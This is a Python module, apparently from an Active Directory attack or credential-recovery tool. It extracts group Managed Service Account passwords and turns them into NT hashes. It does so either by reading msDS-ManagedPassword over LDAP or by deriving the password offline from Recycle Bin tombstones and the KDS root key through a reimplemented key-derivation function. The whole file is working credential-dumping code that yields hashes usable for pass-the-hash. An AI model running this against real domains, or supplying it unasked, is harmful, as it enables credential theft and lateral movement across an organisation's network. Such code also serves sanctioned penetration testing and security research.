"""
gMSA password extraction — online and offline.

Online  (gmsa-dump): reads msDS-ManagedPassword from a live restored gMSA
        via impacket LDAP with NTLM signing.

Offline (offline-gmsa-dump): derives the password without restoring the gMSA,
        by reading msDS-ManagedPasswordId from ADRB and the KDS root key from
        the Configuration partition, then running SP800-108 CTR-HMAC-SHA512.
"""
from __future__ import annotations

import hmac
import struct
import uuid
import hashlib

from impacket.ldap import ldap as _impacket_ldap
from impacket.ldap import ldapasn1 as _impacket_ldapasn1


def _parse_managed_password_blob(data: bytes) -> bytes:
    """Parse MSDS-MANAGEDPASSWORD_BLOB, return CurrentPassword without UTF-16LE null terminator.

    Blob layout (MS-ADTS 2.2.19):
      +0  Version                         (USHORT)
      +2  Reserved                        (USHORT)
      +4  Length                          (ULONG)
      +8  CurrentPasswordOffset           (USHORT)  typically 0x10
      +10 PreviousPasswordOffset          (USHORT)  0 = no previous password
      +12 QueryPasswordIntervalOffset     (USHORT)
      +14 UnchangedPasswordIntervalOffset (USHORT)
      +16 Data ...
    """
    current_pwd_off = struct.unpack_from("<H", data, 8)[0]
    prev_pwd_off    = struct.unpack_from("<H", data, 10)[0]
    query_int_off   = struct.unpack_from("<H", data, 12)[0]

    end = prev_pwd_off if prev_pwd_off != 0 else query_int_off
    current_password = data[current_pwd_off:end]
    return current_password[:-2]   # strip trailing UTF-16LE null terminator (\x00\x00)


def _nt_hash(password_bytes: bytes) -> str:
    return hashlib.new("md4", password_bytes).hexdigest()


def read_gmsa_password(host: str, base_dn: str, domain: str,
                       username: str, password: str, hashes: str | None,
                       sam: str) -> dict:
    """Read msDS-ManagedPassword from a live gMSA and return the NT hash.

    Uses impacket LDAPConnection with NTLM signing (same as nxc --gmsa).
    The gMSA must exist in live AD — restore it from ADRB first if deleted.
    Requires DA or membership in msDS-GroupMSAMembership.
    """
    lm_hash = nt_hash_val = ""
    if hashes:
        parts = hashes.split(":")
        lm_hash     = parts[0] if len(parts) > 1 else ""
        nt_hash_val = parts[-1]

    ldap_url = f"ldap://{host}"
    try:
        conn = _impacket_ldap.LDAPConnection(url=ldap_url, baseDN=base_dn, dstIp=host)
        conn.login(username, password, domain, lm_hash, nt_hash_val)
    except Exception as exc:
        return {"error": f"LDAP connection failed: {exc}"}

    sam_filter = sam.rstrip("$") + "$"
    search_filter = (
        f"(&(objectClass=msDS-GroupManagedServiceAccount)"
        f"(sAMAccountName={sam_filter}))"
    )

    try:
        resp = conn.search(
            searchBase=base_dn,
            searchFilter=search_filter,
            attributes=["sAMAccountName", "msDS-ManagedPassword"],
        )
    except Exception as exc:
        return {"error": f"LDAP search failed: {exc}"}

    entry_dn = entry_sam = pwd_blob = None
    for item in resp:
        if not isinstance(item, _impacket_ldapasn1.SearchResultEntry):
            continue
        entry_dn = str(item["objectName"])
        for attr in item["attributes"]:
            name = str(attr["type"])
            vals = attr["vals"].components
            if not vals:
                continue
            if name == "sAMAccountName":
                entry_sam = str(vals[0])
            elif name == "msDS-ManagedPassword":
                pwd_blob = bytes(vals[0])
        break  # take first match

    if not entry_dn:
        return {"error": f"gMSA not found in live AD: {sam} "
                         "(restore it from ADRB first, or check the name)"}

    if not pwd_blob:
        return {
            "error": "msDS-ManagedPassword is empty — "
                     "current user is not in msDS-GroupMSAMembership and is not DA",
            "sam": entry_sam or sam,
            "dn":  entry_dn,
        }

    try:
        current_password = _parse_managed_password_blob(pwd_blob)
    except Exception as exc:
        return {"error": f"Failed to parse msDS-ManagedPassword blob: {exc}"}

    return {
        "sam":     entry_sam or sam,
        "dn":      entry_dn,
        "nt_hash": _nt_hash(current_password),
    }


# ── ADRB helper used by the `list` command ───────────────────────────────────

def parse_password_id(blob: bytes) -> dict:
    """Parse msDS-ManagedPasswordId blob (survives deletion in ADRB).

    Structure:
      +0  Version   (4 bytes)
      +4  Magic     (4 bytes) = 'KDSK'
      +8  Flags     (4 bytes)
      +12 L0Index   (4 bytes LE)
      +16 L1Index   (4 bytes LE)
      +20 L2Index   (4 bytes LE)
      +24 RootKeyId (16 bytes, GUID bytes_le)
    """
    if len(blob) < 40:
        raise ValueError(f"Blob too short: {len(blob)} bytes")
    l0_idx   = struct.unpack_from("<I", blob, 12)[0]
    l1_idx   = struct.unpack_from("<I", blob, 16)[0]
    l2_idx   = struct.unpack_from("<I", blob, 20)[0]
    root_key = uuid.UUID(bytes_le=blob[24:40])
    return {
        "magic":       blob[4:8].decode("ascii", errors="replace"),
        "l0_idx":      l0_idx,
        "l1_idx":      l1_idx,
        "l2_idx":      l2_idx,
        "root_key_id": str(root_key),
    }


# ── Offline KDS derivation ────────────────────────────────────────────────────

# DefaultGMSASecurityDescriptor: grants S-1-5-9 (Enterprise Domain Controllers)
# full access.  Used by Windows KDS when computing the SD-gated L1 key.
_DEFAULT_GMSA_SD = bytes([
    0x01,0x00,0x04,0x80,0x30,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x14,0x00,0x00,0x00,0x02,0x00,0x1c,0x00,0x01,0x00,0x00,0x00,0x00,0x00,
    0x14,0x00,0x9f,0x01,0x12,0x00,0x01,0x01,0x00,0x00,0x00,0x00,0x00,0x05,0x09,
    0x00,0x00,0x00,0x01,0x01,0x00,0x00,0x00,0x00,0x00,0x05,0x12,0x00,0x00,0x00,
])

_KDS_LABEL  = "KDS service\0".encode("utf-16-le")   # 24 bytes
_GMSA_LABEL = "GMSA PASSWORD\0".encode("utf-16-le") # 28 bytes


def _sp800_108(key: bytes, label_bytes: bytes, context: bytes, output_len: int) -> bytes:
    """SP800-108 counter-mode KDF with HMAC-SHA512 (Microsoft KDS variant).

    Format per iteration: CTR(BE-32) || label || \\x00 || context || bitlen(BE-32)
    """
    blen   = (output_len * 8).to_bytes(4, 'big')
    result = b""
    c      = 1
    while len(result) < output_len:
        ctr     = c.to_bytes(4, 'big')
        data    = ctr + label_bytes + b'\x00' + context + blen
        result += hmac.new(key, data, hashlib.sha512).digest()
        c      += 1
    return result[:output_len]


def _kds_context(guid_le: bytes, l0: int, l1: int, l2: int) -> bytes:
    """Build the 28-byte KDF context: GUID_LE(16) || L0(i32LE) || L1(i32LE) || L2(i32LE).

    Pass -1 for levels not yet specified (encodes as 0xffffffff).
    """
    return (guid_le
            + l0.to_bytes(4, 'little', signed=True)
            + l1.to_bytes(4, 'little', signed=True)
            + l2.to_bytes(4, 'little', signed=True))


def _derive_kds_l2_key(root_key_material: bytes, guid: uuid.UUID,
                        l0: int, l1: int, l2: int) -> bytes:
    """Derive the L2 private key from KDS root key material.

    Replicates Windows KdsSvc GenerateL1Key + GenerateL2Key offline:

      1. L0_pub   = sp800_108(root_key, KDS_LABEL, ctx(l0,-1,-1), 64)
      2. A        = sp800_108(L0_pub,   KDS_LABEL, ctx(l0,31,-1) + DefaultGMSASD, 64)
      3. L1_key   = countdown A from l1=30 down to l1=actual (l2=-1 fixed)
                    — skipped when actual l1 == 31
      4. L2_priv  = countdown L1_key from l2=31 down to l2=actual (l1=actual fixed)
    """
    guid_le = guid.bytes_le

    # Step 1 — L0 public key
    l0_pub = _sp800_108(root_key_material, _KDS_LABEL,
                        _kds_context(guid_le, l0, -1, -1), 64)

    # Step 2 — SD-gated single derivation at l1=31
    ctx_sd = _kds_context(guid_le, l0, 31, -1) + _DEFAULT_GMSA_SD
    a_key  = _sp800_108(l0_pub, _KDS_LABEL, ctx_sd, 64)

    # Step 3 — L1 countdown: 30 → l1  (skipped if l1 == 31)
    l1_key = a_key
    for i in range(31 - l1):               # 0 iterations when l1==31
        l1_key = _sp800_108(l1_key, _KDS_LABEL,
                            _kds_context(guid_le, l0, 30 - i, -1), 64)

    # Step 4 — L2 countdown: 31 → l2
    l2_key = l1_key
    for i in range(32 - l2):
        l2_key = _sp800_108(l2_key, _KDS_LABEL,
                            _kds_context(guid_le, l0, l1, 31 - i), 64)

    return l2_key


def _gmsa_password_from_l2(l2_key: bytes, sid_bytes: bytes) -> bytes:
    """Derive the 256-byte gMSA password from the L2 key and the account SID."""
    return _sp800_108(l2_key, _GMSA_LABEL, sid_bytes, 256)


def read_kds_root_key(conn, base_dn: str, root_key_guid_str: str) -> bytes | None:
    """Read the 64-byte KDS root key material from the Configuration partition."""
    from ldap3 import BASE
    key_dn = (
        f"CN={root_key_guid_str},"
        f"CN=Master Root Keys,"
        f"CN=Group Key Distribution Service,"
        f"CN=Services,"
        f"CN=Configuration,{base_dn}"
    )
    conn.search(key_dn, "(objectClass=*)", BASE, attributes=["msKds-RootKeyData"])
    if not conn.entries or "msKds-RootKeyData" not in conn.entries[0]:
        return None
    raw = conn.entries[0]["msKds-RootKeyData"].raw_values
    return raw[0] if raw else None


def offline_gmsa_dump(conn, base_dn: str, sam: str) -> dict:
    """Compute the NT hash of a deleted gMSA without restoring it.

    Reads msDS-ManagedPasswordId and objectSid from ADRB, fetches the KDS root
    key from the Configuration partition, and derives the password via SP800-108.
    """
    from ldap3 import LEVEL
    from .adrb import SHOW_DELETED

    sam_filter = sam.rstrip("$") + "$"
    conn.search(
        search_base=f"CN=Deleted Objects,{base_dn}",
        search_filter=f"(&(isDeleted=TRUE)(sAMAccountName={sam_filter}))",
        search_scope=LEVEL,
        attributes=["sAMAccountName", "msDS-ManagedPasswordId", "objectSid", "whenDeleted"],
        controls=SHOW_DELETED,
    )

    if not conn.entries:
        return {"error": f"'{sam}' not found in ADRB — ensure ADRB is enabled and the gMSA was deleted"}

    # If multiple tombstones exist (multiple reset cycles), take the most recent
    entries = sorted(
        conn.entries,
        key=lambda e: str(e["whenDeleted"].value) if "whenDeleted" in e else "",
        reverse=True,
    )
    entry = entries[0]

    pwd_id_raw = (entry["msDS-ManagedPasswordId"].raw_values or [None])[0]
    if not pwd_id_raw:
        return {"error": "msDS-ManagedPasswordId missing — gMSA may predate ADRB enablement"}

    sid_raw = (entry["objectSid"].raw_values or [None])[0]
    if not sid_raw:
        return {"error": "objectSid missing from ADRB entry"}

    entry_sam = str(entry["sAMAccountName"].value)

    try:
        pwd_id = parse_password_id(pwd_id_raw)
    except Exception as exc:
        return {"error": f"Failed to parse msDS-ManagedPasswordId: {exc}"}

    guid = uuid.UUID(pwd_id["root_key_id"])

    root_key_material = read_kds_root_key(conn, base_dn, pwd_id["root_key_id"])
    if not root_key_material:
        return {
            "error": (
                f"KDS root key not found: {pwd_id['root_key_id']}\n"
                "  Requires DA access to the Configuration partition."
            )
        }

    try:
        l2_key  = _derive_kds_l2_key(root_key_material, guid,
                                      pwd_id["l0_idx"], pwd_id["l1_idx"], pwd_id["l2_idx"])
        gmsa_pw = _gmsa_password_from_l2(l2_key, sid_raw)
    except Exception as exc:
        return {"error": f"Key derivation failed: {exc}"}

    return {
        "sam":      entry_sam,
        "nt_hash":  _nt_hash(gmsa_pw),
        "root_key": pwd_id["root_key_id"],
        "kds":      f"L0={pwd_id['l0_idx']}  L1={pwd_id['l1_idx']}  L2={pwd_id['l2_idx']}",
    }
